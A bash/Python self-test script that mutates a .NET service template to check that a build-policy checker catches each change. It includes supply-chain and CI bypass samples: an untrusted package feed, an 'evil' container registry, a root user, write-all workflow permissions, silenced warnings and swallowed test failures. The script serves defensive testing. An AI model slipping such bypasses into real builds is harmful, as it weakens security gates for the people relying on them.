#!/usr/bin/env bash
# service-dotnet-selftest.sh: drives the SHIPPED check against a copy of the real module (green control) and one or
# more mutations per rule, including the bypasses a reviewer found (B01-B23) and ten more the author invented
# (C01-C12). A case is GREEN only when (1) the mutation was APPLIED (the old text was present, or the file was
# created), (2) the check exits non-zero and (3) prints `FAIL <rule>: ...` with the expected message fragment.
# Rule cases run the check's embedded program in-process (milliseconds); the "wrapper" cases run the shipped bash
# wrapper end to end (argument parsing, default directory, exit code) and the assembled gates/unit-check.sh.
# Hermetic (bash + python3). Env: SELFTEST_ONLY_RULE=<rule> runs that rule's cases only (the neuter script uses
# it); SERVICE_DOTNET_ROOT=<module copy> tests that tree instead of this one; SELFTEST_ANNOUNCE_ONLY=1 prints the
# manifest line and stops. Exit 0 only when every case is green.
set -uo pipefail
mod="${SERVICE_DOTNET_ROOT:-$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)}"
if [ -f "$mod/module.json" ]; then echo "manifest cases: run"; else echo "manifest cases: skipped (no module.json: assembled repository)"; fi
[ -z "${SELFTEST_ANNOUNCE_ONLY:-}" ] || exit 0
work="$(mktemp -d)"; trap 'rm -rf "$work"' EXIT
mkdir "$work/m"; (cd "$mod" && tar --exclude=bin --exclude=obj --exclude=.cache -cf - .) | (cd "$work/m" && tar -xf -)
export SELFTEST_MOD="$work/m"
python3 -I -B - <<'PYSELF'
import contextlib, io, os, re, shutil, subprocess, sys

M, ONLY = os.environ["SELFTEST_MOD"], os.environ.get("SELFTEST_ONLY_RULE", "")
CHECK = os.path.join(M, "scripts", "service-dotnet-check.sh")
T = "template/"
passed = failed = 0

def say(ok, msg):
    global passed, failed
    if ok:
        passed += 1; print("ok   " + msg)
    else:
        failed += 1; print("FAIL " + msg)

def bash(script, *args, timeout=120):
    p = subprocess.run(["bash", script, *args], capture_output=True, text=True, timeout=timeout)
    return p.returncode, p.stdout + p.stderr

CODE = compile(re.search(r"<<'PYCHECK'\n(.*?)\nPYCHECK\n", open(CHECK, encoding="utf-8").read(), re.S).group(1), "service-dotnet-check", "exec")

def run(rule, trx="", console=""):
    buf, saved = io.StringIO(), sys.argv
    sys.argv = ["-", M + "/template", M, "1", rule, CHECK, "0", trx, console]
    rc = 0
    try:
        with contextlib.redirect_stdout(buf):
            try:
                exec(CODE, {"__name__": "__main__"})
            except SystemExit as e:
                rc = e.code if isinstance(e.code, int) else 1
    finally:
        sys.argv = saved
    return rc, buf.getvalue()

def rd(rel):
    with open(os.path.join(M, rel), encoding="utf-8") as f:
        return f.read()

def wr(rel, s):
    p = os.path.join(M, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    if isinstance(s, bytes):
        with open(p, "wb") as f:
            f.write(s)
    else:
        with open(p, "w", encoding="utf-8") as f:
            f.write(s)

def verdict(rule, name, msg):
    rc, out = run(rule)
    hit = [l for l in out.split("\n") if l.startswith("FAIL " + rule + ":") and msg in l]
    say(rc != 0 and bool(hit), "%s -> RED (%s: %s)%s" % (name, rule, msg, "" if hit else " :: got " + out.strip()[:200]))
    if rc != 0 and bool(hit): print("MUTATION-RED: " + name)

def case(rule, name, rel, old, new, msg):
    if ONLY and rule != ONLY:
        return
    src = rd(rel)
    if old not in src:
        return say(False, "%s: mutation NOT APPLIED (%r absent from %s)" % (name, old[:50], rel))
    wr(rel, src.replace(old, new, 1))
    try:
        verdict(rule, name, msg)
    finally:
        wr(rel, src)

def append(rule, name, rel, text, msg):
    if ONLY and rule != ONLY:
        return
    src = rd(rel)
    wr(rel, src + text)
    try:
        verdict(rule, name, msg)
    finally:
        wr(rel, src)

def addfile(rule, name, rel, content, msg):
    if ONLY and rule != ONLY:
        return
    if os.path.exists(os.path.join(M, rel)):
        return say(False, "%s: mutation NOT APPLIED (%s already exists)" % (name, rel))
    wr(rel, content)
    try:
        verdict(rule, name, msg)
    finally:
        os.remove(os.path.join(M, rel))
        d = os.path.dirname(os.path.join(M, rel))
        while d.startswith(M + "/template/") and not os.listdir(d):
            os.rmdir(d); d = os.path.dirname(d)

def delete(rule, name, rel, msg):
    if ONLY and rule != ONLY:
        return
    path = os.path.join(M, rel); keep = path + ".keep"
    os.rename(path, keep)
    try:
        verdict(rule, name, msg)
    finally:
        os.rename(keep, path)

def green(rule, name, rel, text):
    if ONLY and rule != ONLY:
        return
    src = rd(rel)
    wr(rel, src + text)
    try:
        rc, out = run(rule)
        say(rc == 0, "%s -> stays GREEN (%s)%s" % (name, rule, "" if rc == 0 else " :: " + out.strip()[:160]))
    finally:
        wr(rel, src)

# ---- control + wrapper (the shipped bash, end to end) -------------------------------------------------------
rc, out = run("")
if not ONLY or ONLY == "wrapper":
    say(rc == 0 and out.strip() == "service-dotnet-check: ok", "control (in-process, all rules): the template is green (%s)" % out.strip().split("\n")[-1][:80])
rules = re.findall(r'^@rule\("([a-z-]+)"\)', open(CHECK, encoding="utf-8").read(), re.M)
if not ONLY:
    say(len(rules) >= 16, "the check has %d rules" % len(rules))

def wrapper():
    rc, out = bash(CHECK, "--manifest", M + "/template")
    say(rc == 0 and out.strip().endswith("service-dotnet-check: ok"), "wrapper: clean tree -> rc 0 and `ok` (%s)" % out.strip().split("\n")[-1][:60])
    rc, out = bash(CHECK, "--only", "nope"); say(rc == 2, "wrapper: unknown --only rule -> rc 2")
    rc, out = bash(CHECK, "--bogus"); say(rc == 2, "wrapper: unknown flag -> rc 2")
    g = T + "global.json"; src = rd(g)
    wr(g, src.replace('"disable"', '"latestMajor"', 1))
    try:
        rc, out = bash(CHECK, M + "/template")
        say(rc == 1 and "FAIL pins: global.json is pinned infrastructure" in out and out.strip().endswith("service-dotnet-check: FAIL 1"), "wrapper: broken tree -> rc 1, the message and `FAIL 1`")
        rc, out = bash(CHECK)  # default directory = the module's template/
        say(rc == 1 and "FAIL pins: global.json is pinned infrastructure" in out, "wrapper: no directory argument -> the default tree is checked (rc 1 on a broken one)")
        rc, out = bash(M + "/template/gates/unit-check.sh", M + "/template")
        say(rc == 1 and "FAIL pins: global.json is pinned infrastructure" in out, "wrapper: the assembled gates/unit-check.sh -> rc 1 on a broken tree")
        rc, out = bash(M + "/template/gates/unit-check.sh")
        say(rc == 1 and "FAIL pins: global.json is pinned infrastructure" in out, "wrapper: gates/unit-check.sh with no argument checks its own unit (rc 1)")
    finally:
        wr(g, src)
    alt = M + "/alt"
    shutil.copytree(M + "/template", alt)
    try:
        with open(alt + "/global.json", "w") as f:
            f.write(src.replace('"disable"', '"latestMajor"', 1))
        rc, out = bash(CHECK, alt)
        say(rc == 1 and "FAIL pins: global.json is pinned infrastructure" in out, "wrapper: the directory ARGUMENT is honoured (a broken copy elsewhere, rc 1)")
        rc, out = bash(CHECK, M + "/no-such-dir")
        say(rc != 0, "wrapper: a missing directory is a failure")
        with open(alt + "/global.json", "w") as f:
            f.write(src)
        bs = alt + "/BannedSymbols.txt"
        with open(bs, "w") as f:
            f.write("// nothing banned\n")
        rc, out = bash(CHECK, "--only", "zones", alt)
        say(rc == 0 and out.strip() == "service-dotnet-check: ok", "wrapper: --only runs just that rule (a tree broken elsewhere is green for zones)")
        rc, out = bash(CHECK, "--only", "pins", alt)
        say(rc == 1 and "FAIL pins: BannedSymbols.txt" in out, "wrapper: --only pins finds the emptied list")
    finally:
        shutil.rmtree(alt)
if not ONLY or ONLY == "wrapper":
    wrapper()

# ---- files / the reviewer's discovery bypasses ---------------------------------------------------------------
POUT = "is outside the pinned build-file set"
addfile("files", "B01 nested Directory.Build.targets", T + "src/Svc.Core/Directory.Build.targets", "<Project><PropertyGroup><Nullable>disable</Nullable><TreatWarningsAsErrors>false</TreatWarningsAsErrors><RunAnalyzers>false</RunAnalyzers></PropertyGroup></Project>\n", "src/Svc.Core/Directory.Build.targets " + POUT)
addfile("files", "B02 nested Directory.Build.props", T + "src/Svc.Core/Directory.Build.props", "<Project><PropertyGroup><NoWarn>CS8600</NoWarn></PropertyGroup></Project>\n", "src/Svc.Core/Directory.Build.props " + POUT)
addfile("files", "B03 Directory.Build.rsp", T + "Directory.Build.rsp", "-p:Nullable=disable\n", "Directory.Build.rsp " + POUT)
addfile("files", "B05 nested .editorconfig severity none", T + "src/Svc.Core/.editorconfig", "[*.cs]\ndotnet_diagnostic.CA1062.severity = none\n", "src/Svc.Core/.editorconfig " + POUT)
addfile("files", "B21 a new csproj", T + "src/Evil/Evil.csproj", '<Project Sdk="Microsoft.NET.Sdk"></Project>\n', "src/Evil/Evil.csproj " + POUT)
addfile("files", "C13 a .ruleset", T + "x.ruleset", "<RuleSet />\n", "x.ruleset " + POUT)
addfile("files", "C14 a .globalconfig", T + "src/Svc.Core/.globalconfig", "is_global = true\n", ".globalconfig " + POUT)
delete("files", "no Directory.Packages.props", T + "Directory.Packages.props", "missing Directory.Packages.props")
delete("files", "no unit-check copy", T + "gates/unit-check.sh", "missing gates/unit-check.sh")

# ---- single-file configs ---------------------------------------------------------------------------------------
case("pins", "rollForward latestMajor", T + "global.json", '"disable"', '"latestMajor"', "is pinned infrastructure")
case("pins", "prerelease allowed", T + "global.json", '"allowPrerelease": false', '"allowPrerelease": true', "is pinned infrastructure")
case("pins", "floating sdk", T + "global.json", '"10.0.404"', '"10.0"', "is pinned infrastructure")
case("pins", "http source", T + "nuget.config", "https://api.nuget.org", "http://api.nuget.org", "is pinned infrastructure")
case("pins", "second source", T + "nuget.config", '<add key="nuget.org"', '<add key="evil" value="https://e.example/v3/index.json" /><add key="nuget.org"', "is pinned infrastructure")
case("pins", "no clear", T + "nuget.config", "<clear />", "", "is pinned infrastructure")
case("central-packages", "floating version", T + "Directory.Packages.props", 'Include="OpenTelemetry.Extensions.Hosting" Version="1.21.0"', 'Include="OpenTelemetry.Extensions.Hosting" Version="1.*"', "not an exact PackageVersion")
case("central-packages", "transitive pinning off", T + "Directory.Packages.props", "<CentralPackageTransitivePinningEnabled>true", "<CentralPackageTransitivePinningEnabled>false", "CentralPackageTransitivePinningEnabled is not true")
case("pins", "B04 Import in the root props", T + "Directory.Build.props", "</Project>", '<Import Project="evil.targets" /></Project>', "is pinned infrastructure")
case("pins", "C01 NoWarn in the root props", T + "Directory.Build.props", "</Project>", "<PropertyGroup><NoWarn>CS8600</NoWarn></PropertyGroup></Project>", "is pinned infrastructure")
case("pins", "C06 conditional group", T + "Directory.Build.props", "<PropertyGroup>", "<PropertyGroup Condition=\"'$(CI)' == ''\">", "is pinned infrastructure")
case("pins", "warnaserror off", T + "Directory.Build.props", "<TreatWarningsAsErrors>true", "<TreatWarningsAsErrors>false", "is pinned infrastructure")
case("pins", "Target in the root props", T + "Directory.Build.props", "</Project>", '<Target Name="X" AfterTargets="Build" /></Project>', "is pinned infrastructure")
append("pins", "root editorconfig turns a rule off", T + ".editorconfig", "\n[*.cs]\ndotnet_diagnostic.CA2000.severity = none\n", "is pinned infrastructure")
append("pins", "unknown editorconfig key", T + ".editorconfig", "\nroslynator_analyzers.enabled_by_default = false\n", "is pinned infrastructure")

# ---- projects, zones --------------------------------------------------------------------------------------------
case("project-props", "C02 Nullable disable in a csproj", T + "src/Svc.Core/Svc.Core.csproj", "</Project>", "<PropertyGroup><Nullable>disable</Nullable></PropertyGroup></Project>", "property Nullable is outside the allowlist")
case("project-props", "C03 Target in a csproj", T + "src/Svc.Shell/Svc.Shell.csproj", "</Project>", '<Target Name="X" /></Project>', "outside the allowlist")
case("project-props", "C05 Compile glob in a csproj", T + "src/Svc.Core/Svc.Core.csproj", "</Project>", '<ItemGroup><Compile Include="../**/*.cs" /></ItemGroup></Project>', "item Compile is outside the allowlist")
case("project-props", "Import in a csproj", T + "src/Svc.Core/Svc.Core.csproj", "</Project>", '<Import Project="x.props" /></Project>', "element Import is outside the allowlist")
case("project-props", "Condition in a csproj", T + "src/Svc.Core/Svc.Core.csproj", "<Project ", '<Project Condition="true" ', "carries a Condition")
case("zones", "B09 two references in one Include", T + "src/Svc.Orchestration/Svc.Orchestration.csproj", 'Include="../Svc.Core/Svc.Core.csproj"', 'Include="../Svc.Shell/Svc.Shell.csproj;../Svc.Core/Svc.Core.csproj"', "the zone graph says")
case("zones", "C04 backslash reference to the shell", T + "src/Svc.Core/Svc.Core.csproj", "</Project>", '<ItemGroup><ProjectReference Include="..\\Svc.Shell\\Svc.Shell.csproj" /></ItemGroup></Project>', "the zone graph says")
case("zones", "package in an inner zone", T + "src/Svc.Core/Svc.Core.csproj", "</Project>", '<ItemGroup><PackageReference Include="OpenTelemetry" /></ItemGroup></Project>', "inner zones stay free of packages")
case("zones", "InternalsVisibleTo for someone else", T + "src/Svc.Shell/Svc.Shell.csproj", "</Project>", '<ItemGroup><InternalsVisibleTo Include="Evil" /></ItemGroup></Project>', "InternalsVisibleTo")
case("zones", "the shell no longer references core", T + "src/Svc.Shell/Svc.Shell.csproj", 'Include="../Svc.Core/Svc.Core.csproj"', 'Include="../Svc.Shell/Svc.Shell.csproj"', "the zone graph says")
delete("zones", "no boundary test", T + "tests/Svc.Tests/Architecture/BoundaryTests.cs", "no boundary test")

# ---- sources --------------------------------------------------------------------------------------------------------
CORE = T + "src/Svc.Core/Outcome.cs"
append("zone-sources", "B10 Type.GetType in core", CORE, '\ninternal static class Evil1 { internal static object? Make() => System.Type.GetType("A.B"); }\n', "no ambient I/O")
append("zone-sources", "W4 Environment in core", CORE, '\ninternal static class Evil2 { internal static string? Read() => Environment.GetEnvironmentVariable("A"); }\n', "no ambient I/O")
append("zone-sources", "C12 global:: File in core", CORE, '\ninternal static class Evil3 { internal static bool Has() => global::System.IO.File.Exists("a"); }\n', "no ambient I/O")
append("zone-sources", "DateTime.UtcNow in core", CORE, "\ninternal static class Evil4 { internal static object Now() => DateTime.UtcNow; }\n", "no ambient I/O")
green("zone-sources", "comments and strings do not trip the zone rule", CORE, '\n// Environment.Now System.IO.File Type.GetType\ninternal static class Fine1 { internal const string S = "Type.GetType(x) Environment.Exit"; }\n')
append("suppressions", "B06 bare pragma then a comment", CORE, "\n#pragma warning disable\n// restored later\n", "directive")
append("suppressions", "B07 SuppressMessage", CORE, '\n[System.Diagnostics.CodeAnalysis.SuppressMessage("a", "b")]\ninternal static class Evil5 { }\n', "SuppressMessage")
append("suppressions", "B08 UnconditionalSuppressMessage", CORE, '\n[UnconditionalSuppressMessage("a", "b")]\ninternal static class Evil6 { }\n', "SuppressMessage")
append("suppressions", "a #nullable directive", CORE, "\n#nullable disable\n", "directive")
append("suppressions", "a pragma for a rule not on the list", CORE, "\n#pragma warning disable CS8600\n", "is not allowlisted")
green("suppressions", "a pragma inside a comment or string is not a directive", CORE, '\n// #pragma warning disable\ninternal static class Fine2 { internal const string S = "#nullable disable"; }\n')
addfile("env-one-place", "B22 configuration read outside the config file", T + "src/Svc.Shell/Platform/Other.cs", 'namespace Svc.Shell.Platform;\ninternal static class Other { internal static string? S(Microsoft.Extensions.Configuration.IConfiguration c) => c.GetConnectionString("x"); }\n', "must be only")

# ---- locks --------------------------------------------------------------------------------------------------------------
SHELL_LOCK = T + "src/Svc.Shell/packages.lock.json"
case("lock-files", "B23 a Transitive resolved version changed", SHELL_LOCK, '"resolved": "1.21.0",\n        "contentHash": "ynAzNO', '"resolved": "1.20.0",\n        "contentHash": "ynAzNO', "one version and hash per package")
case("lock-files", "a content hash blanked", SHELL_LOCK, '"contentHash": "ynAzNO', '"contentHashX": "ynAzNO', "no contentHash")
case("lock-files", "a Direct requested range", SHELL_LOCK, '"requested": "[1.21.0, )"', '"requested": "[1.0.0, )"', "is not the exact central version")
delete("lock-files", "a lock file missing", SHELL_LOCK, "missing or unreadable")
case("config-keys", "a key documented but not read", T + "README.md", "`SVC_PORT`", "`SVC_PORTX`", "is documented but not in ServiceConfig.Keys")

# ---- images, docker ---------------------------------------------------------------------------------------------------------
case("pins", "B18 another registry", T + "image.lock", "mcr.microsoft.com/dotnet/sdk:10.0@", "docker.io/evil/chiseled@", "is pinned infrastructure")
case("pins", "W1 a :latest tag", T + "image.lock", "dotnet/sdk:10.0@", "dotnet/sdk:latest@", "is pinned infrastructure")
case("pins", "a tag without a digest", T + "image.lock", "-noble-chiseled@sha256", "-noble-chiseled#sha256", "is pinned infrastructure")
case("pins", "an extra key", T + "image.lock", "SDK_IMAGE=", "EXTRA=x\nSDK_IMAGE=", "is pinned infrastructure")
case("pins", "root user", T + "Dockerfile", "USER 64198", "USER 0", "is pinned infrastructure")
case("pins", "an ARG default replaces the image", T + "Dockerfile", "ARG SDK_IMAGE\n", "ARG SDK_IMAGE=docker.io/evil/sdk\n", "is pinned infrastructure")
case("pins", "a third stage", T + "Dockerfile", "FROM ${RUNTIME_IMAGE}\n", "FROM docker.io/evil/x\nFROM ${RUNTIME_IMAGE}\n", "is pinned infrastructure")
case("pins", "C08 an ENV that changes the compiler", T + "Dockerfile", "STOPSIGNAL SIGTERM", "ENV NoWarn=CS8600\nSTOPSIGNAL SIGTERM", "is pinned infrastructure")
case("pins", "a shell in the runtime stage", T + "Dockerfile", "USER 64198\n", "USER 64198\nRUN echo hi\n", "is pinned infrastructure")
case("pins", "bare obj/", T + ".dockerignore", "**/obj/", "obj/", "is pinned infrastructure")
case("gitignore", "StrykerOutput not ignored", T + ".gitignore", "StrykerOutput/", "Other/", "is not ignored")

# ---- commands, makefile ----------------------------------------------------------------------------------------------------------
case("pins", "B11 -p:Nullable=disable on the build", T + "unit.mk", "-c Release --no-restore -warnaserror", "-c Release --no-restore -warnaserror -p:Nullable=disable", "is pinned infrastructure")
case("pins", "B13 -p:RestoreLockedMode=False on restore", T + "unit.mk", "restore $(SLN) --locked-mode", "restore $(SLN) --locked-mode -p:RestoreLockedMode=False", "is pinned infrastructure")
case("pins", "B14 Dockerfile publish with TreatWarningsAsErrors off", T + "Dockerfile", "--no-restore -o /out", "--no-restore -p:TreatWarningsAsErrors=false -o /out", "is pinned infrastructure")
case("pins", "an upper-case /P: switch", T + "unit.mk", "--results-directory .cache/results |", "--results-directory .cache/results /P:WarningLevel=0 |", "is pinned infrastructure")
case("pins", "a --property switch", T + "unit.mk", "dotnet format $(SLN) --verify-no-changes --no-restore", "dotnet format $(SLN) --verify-no-changes --no-restore --property:X=1", "is pinned infrastructure")
case("pins", "the unlocked restore outside relock", T + "unit.mk", "restore $(SLN) --locked-mode", "restore $(SLN) -p:RestoreLockedMode=false --force-evaluate", "is pinned infrastructure")
case("pins", "an unlisted subcommand", T + "unit.mk", "dotnet tool restore", "dotnet nuget push x", "is pinned infrastructure")
append("pins", "C09 a property exported by the gate runner", T + "gates/in-dotnet.sh", '\nexport X="-p:Nullable=disable"\n', "is pinned infrastructure")
case("pins", "B12 || : after the tests", T + "unit.mk", "--results-directory .cache/results |", "--results-directory .cache/results || : |", "is pinned infrastructure")
case("pins", "W3 a leading - on a recipe line", T + "unit.mk", "\t$(IN) dotnet format", "\t-$(IN) dotnet format", "is pinned infrastructure")
case("pins", "; true after the build", T + "unit.mk", "-warnaserror\n", "-warnaserror ; true\n", "is pinned infrastructure")
case("pins", "C07 a NoWarn variable", T + "unit.mk", "IMAGE ?= svc:dev\n", "IMAGE ?= svc:dev\nNoWarn := CS8600\n", "is pinned infrastructure")
case("pins", "verify does not run the lanes", T + "Makefile", "verify: check-fast verify-lanes", "verify: check-fast", "is pinned infrastructure")
case("pins", "mutate dropped from the lanes", T + "Makefile", "test-architecture canary mutate audit", "test-architecture canary audit", "is pinned infrastructure")
case("pins", "a recipe that bypasses the gate runner", T + "unit.mk", "\t$(IN) dotnet format", "\tdotnet format", "is pinned infrastructure")

# ---- tools, banned symbols, observability, production.yaml --------------------------------------------------------------------------
case("pins", "B20 stryker mutation level Basic", T + "tests/Svc.Tests/stryker-core.json", '"Standard"', '"Basic"', "is pinned infrastructure")
case("pins", "B20 stryker since", T + "tests/Svc.Tests/stryker-core.json", '"concurrency": 2', '"concurrency": 2, "since": {"enabled": true}', "is pinned infrastructure")
case("pins", "break threshold lowered", T + "tests/Svc.Tests/stryker-orchestration.json", '"break": 90', '"break": 10', "is pinned infrastructure")
case("pins", "B19 list emptied, names kept in a comment", T + "BannedSymbols.txt", "M:System.DateTime.get_Now();Use", "//M:System.DateTime.get_Now();Use", "is pinned infrastructure")
case("pins", "Random unbanned", T + "BannedSymbols.txt", "T:System.Random;", "//T:System.Random;", "is pinned infrastructure")
case("pins", "an unlisted extra entry", T + "BannedSymbols.txt", "T:System.Random;", "T:System.Foo;x\nT:System.Random;", "is pinned infrastructure")
case("observability", "a metric in the manifest only", T + "observability/emitted-metrics.yaml", "- name: svc_", "- name: svc_zz_", "differ from the manifest")
# ---- alert rules (alert-rules rule; the promtool cases themselves run only in the scaffolding repository's CI) ----------------------------
AR, AT, AL, AB = T + "observability/alerts/dotnet.rules.yml", T + "observability/alerts/dotnet.rules.test.yml", T + "observability/image.lock", T + "observability/RUNBOOK.md"
LOCK_DIGEST = "sha256:9332054523223e2ddc18d8101799d54a4a8d823b030c53216f063a6c117773cd"
green("alert-rules", "the shipped rules, test, lock and runbook agree", T + "observability/RUNBOOK.md", "\nA trailing note.\n")
addfile("closed-world", "a stray file under observability/alerts (class is narrow)", T + "observability/alerts/x.txt", "stray", "alerts/x.txt is neither pinned")
addfile("closed-world", "a stray .md under observability (class is narrow)", T + "observability/notes.md", "stray", "observability/notes.md is neither pinned")
addfile("closed-world", "a second rules file name with an upper-case letter", T + "observability/alerts/Extra.rules.yml", "groups: []\n", "Extra.rules.yml is neither pinned")
delete("alert-rules", "rules file without its test file", AT, "has no sibling dotnet.rules.test.yml")
delete("alert-rules", "rules file without the lock", AL, "needs exactly one prometheus.image line")
delete("alert-rules", "rules file without the runbook", AB, "RUNBOOK.md is missing")
case("alert-rules", "runbook heading removed", AB, "## SvcMetricsAbsent", "## Gone", "SvcMetricsAbsent runbook anchor")
case("alert-rules", "alert heading only inside a code fence", AB, "## SvcMetricsAbsent", "```\n## SvcMetricsAbsent\n```", "SvcMetricsAbsent runbook anchor")
case("alert-rules", "lock digest truncated", AL, LOCK_DIGEST, "sha256:93320545", "64 hex")
case("alert-rules", "prometheus.tag=latest without spaces", AL, "prometheus.tag = v3.16.0", "prometheus.tag=latest", "must not be latest")
case("alert-rules", "runbook annotation dropped", AR, 'runbook: "RUNBOOK.md#svcmetricsabsent"', "note: x", "SvcMetricsAbsent has no runbook annotation")
case("alert-rules", "severity dropped", AR, "labels: {severity: page}", "labels: {team: x}", "SvcMetricsAbsent has no severity")
case("alert-rules", "severity only under annotations", AR, "labels: {severity: page}\n        annotations:", "labels: {team: x}\n        annotations:\n          severity: page", "SvcMetricsAbsent has no severity")
case("alert-rules", "alert with only a quiet case", AT, "alertname: SvcMetricsAbsent", "alertname: Other", "SvcMetricsAbsent has no firing case")
case("alert-rules", "alert with only a firing case", AT, "alertname: SvcMetricsAbsent\n    exp_alerts: []", "alertname: SvcMetricsAbsent\n    exp_alerts:\n    - exp_labels: {severity: page}", "SvcMetricsAbsent has no quiet case")
case("alert-rules", "rule_files names another file", AT, "rule_files:\n- dotnet.rules.yml", "rule_files:\n- other.rules.yml", "rule_files must list exactly dotnet.rules.yml")
case("alert-rules", "rule_files names the file twice", AT, "rule_files:\n- dotnet.rules.yml", "rule_files:\n- dotnet.rules.yml\n- other.rules.yml", "rule_files must list exactly dotnet.rules.yml")
def two_edits(name, rel, e1, e2, msg):
    if ONLY and ONLY != "alert-rules":
        return
    src = rd(rel)
    if e1[0] not in src or e2[0] not in src:
        return say(False, "%s: mutation NOT APPLIED" % name)
    wr(rel, src.replace(e1[0], e1[1], 1).replace(e2[0], e2[1], 1))
    try:
        verdict("alert-rules", name, msg)
    finally:
        wr(rel, src)
RB = 'runbook: "RUNBOOK.md#svcmetricsabsent"'
two_edits("runbook line inside an expr block scalar", AR, (RB, "note: x"), ("expr: absent(svc_build_info)", 'expr: |\n          absent(svc_build_info)\n          ' + RB), "SvcMetricsAbsent has no runbook annotation")
two_edits("runbook annotation outside annotations", AR, (RB, "note: x"), ("labels: {severity: page}", "labels: {severity: page}\n        " + RB), "SvcMetricsAbsent has no runbook annotation")
ABS_HEAD, ABS_SWAP = "      - alert: SvcMetricsAbsent\n        expr: absent(svc_build_info)\n", "      - expr: absent(svc_build_info)\n        alert: SvcMetricsAbsent\n"
two_edits("alert key second in its item, its runbook dropped", AR, (ABS_HEAD, ABS_SWAP), (RB, "note: x"), "SvcMetricsAbsent has no runbook annotation")
two_edits("alert key second in its item, severity dropped", AR, (ABS_HEAD, ABS_SWAP), ("labels: {severity: page}", "labels: {team: x}"), "SvcMetricsAbsent has no severity")
case("alert-rules", "runbook link to another alert's heading", AR, RB, 'runbook: "RUNBOOK.md#svccommandsrejectedratiohigh"', "SvcMetricsAbsent links to RUNBOOK.md#svccommandsrejectedratiohigh")
def edit_green(name, rel, old, new):
    if ONLY and ONLY != "alert-rules":
        return
    src = rd(rel)
    if old not in src:
        return say(False, "%s: mutation NOT APPLIED" % name)
    wr(rel, src.replace(old, new, 1))
    try:
        rc, out = run("alert-rules")
        say(rc == 0, "%s -> stays GREEN (alert-rules)%s" % (name, "" if rc == 0 else " :: " + out.strip()[:200]))
    finally:
        wr(rel, src)
edit_green("alert key second in its item, runbook intact", AR, ABS_HEAD, ABS_SWAP)
edit_green("exp_alerts written before alertname (promtool accepts either order)", AT, "alertname: SvcMetricsAbsent\n    exp_alerts: []", "exp_alerts: []\n    alertname: SvcMetricsAbsent")
# ---- RUNBOOK fences follow CommonMark: ``` and ~~~ open, a closer is the same character, at least as long, no info string ----------------------
H = "## SvcMetricsAbsent"
FENCE_RED = "SvcMetricsAbsent runbook anchor"
case("alert-rules", "alert heading only inside a ~~~ fence", AB, H, "~~~\n" + H + "\n~~~", FENCE_RED)
case("alert-rules", "heading inside a ~~~ fence with an info string", AB, H, "~~~text\n" + H + "\n~~~", FENCE_RED)
case("alert-rules", "heading inside a ~~~ fence that holds a ``` line", AB, H, "~~~\n```\n" + H + "\n```\n~~~", FENCE_RED)
case("alert-rules", "heading inside a ``` fence that holds a ~~~ line", AB, H, "```\n~~~\n" + H + "\n~~~\n```", FENCE_RED)
case("alert-rules", "a shorter fence line does not close a longer fence", AB, H, "````\n```\n" + H + "\n```\n````", FENCE_RED)
case("alert-rules", "a closing fence with an info string does not close", AB, H, "```\n``` x\n" + H + "\n```", FENCE_RED)
case("alert-rules", "an unclosed ~~~ fence runs to the end of the file", AB, H, "~~~\n" + H, FENCE_RED)
edit_green("heading after a closed ~~~ fence counts", AB, H, "~~~\ncode\n~~~\n" + H)
edit_green("heading after a longer closing ~~~ fence counts", AB, H, "~~~\ncode\n~~~~~\n" + H)
edit_green("heading after a closed ``` fence with a ~~~ line inside counts", AB, H, "```\n~~~\n```\n" + H)
edit_green("heading after a ```` fence holding a shorter ``` line counts", AB, H, "````\n```\n````\n" + H)
edit_green("a ``` line with a backtick in its info text is no fence", AB, H, "``` a`b\n" + H)
# a test item without exp_alerts: ONE finding naming the file and the fix, not a misleading "no quiet case"
def missing_exp_alerts(name, old, new):
    if ONLY and ONLY != "alert-rules":
        return
    src = rd(AT)
    if old not in src:
        return say(False, "%s: mutation NOT APPLIED" % name)
    wr(AT, src.replace(old, new, 1))
    try:
        rc, out = run("alert-rules")
        fl = [l for l in out.split("\n") if l.startswith("FAIL alert-rules:")]
        say(rc != 0 and len(fl) == 1 and "dotnet.rules.test.yml: the alert_rule_test for SvcMetricsAbsent has no exp_alerts: add `exp_alerts: []`" in fl[0], "%s -> exactly one RED finding naming the file and the fix (alert-rules) :: %s" % (name, out.strip()[:200]))
        if rc != 0 and len(fl) == 1 and "dotnet.rules.test.yml: the alert_rule_test for SvcMetricsAbsent has no exp_alerts: add `exp_alerts: []`" in fl[0]: print("MUTATION-RED: " + name)
    finally:
        wr(AT, src)
missing_exp_alerts("a quiet case without exp_alerts", "alertname: SvcMetricsAbsent\n    exp_alerts: []", "alertname: SvcMetricsAbsent")
missing_exp_alerts("a quiet case with an empty exp_alerts key", "alertname: SvcMetricsAbsent\n    exp_alerts: []", "alertname: SvcMetricsAbsent\n    exp_alerts:")
edit_green("a quiet case written [ ]", AT, "alertname: SvcMetricsAbsent\n    exp_alerts: []", "alertname: SvcMetricsAbsent\n    exp_alerts: [ ]")
edit_green("a quiet case with an inline comment", AT, "alertname: SvcMetricsAbsent\n    exp_alerts: []", "alertname: SvcMetricsAbsent\n    exp_alerts: []  # quiet")
edit_green("a firing case with a comment before its block list", AT, "alertname: SvcMetricsAbsent\n    exp_alerts:\n    - exp_labels:", "alertname: SvcMetricsAbsent\n    exp_alerts:  # fires\n    - exp_labels:")
case("alert-rules", "the only firing case becomes [ ]", AT, "alertname: SvcMetricsAbsent\n    exp_alerts:\n    - exp_labels:", "alertname: SvcMetricsAbsent\n    exp_alerts: [ ]\n  - eval_time: 10m\n    alertname: Other\n    exp_alerts:\n    - exp_labels:", "SvcMetricsAbsent has no firing case")
case("production-yaml", "a test id that does not exist", T + "production.yaml", "A_histogram_prints_cumulative_buckets_the_inf_bucket_sum_and_count", "A_missing_test", "does not exist")
case("production-yaml", "a header citing an undeclared clause", T + "tests/Svc.Tests/Unit/PrometheusTextTests.cs", "units_ledger/metrics_exposition", "units_ledger/nonexistent", "undeclared clause")

# ---- workflow -----------------------------------------------------------------------------------------------------------------------------
WF = T + ".github/workflows/dotnet-unit.yml"
case("pins", "B15 job-level permissions write-all", WF, "  verify:\n", "  verify:\n    permissions: write-all\n", "is pinned infrastructure")
case("pins", "top-level permissions widened", WF, "  contents: read\n", "  contents: write\n", "is pinned infrastructure")
case("pins", "B16 uses with two spaces and a tag", WF, "- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683", "- uses:  actions/checkout@v4", "is pinned infrastructure")
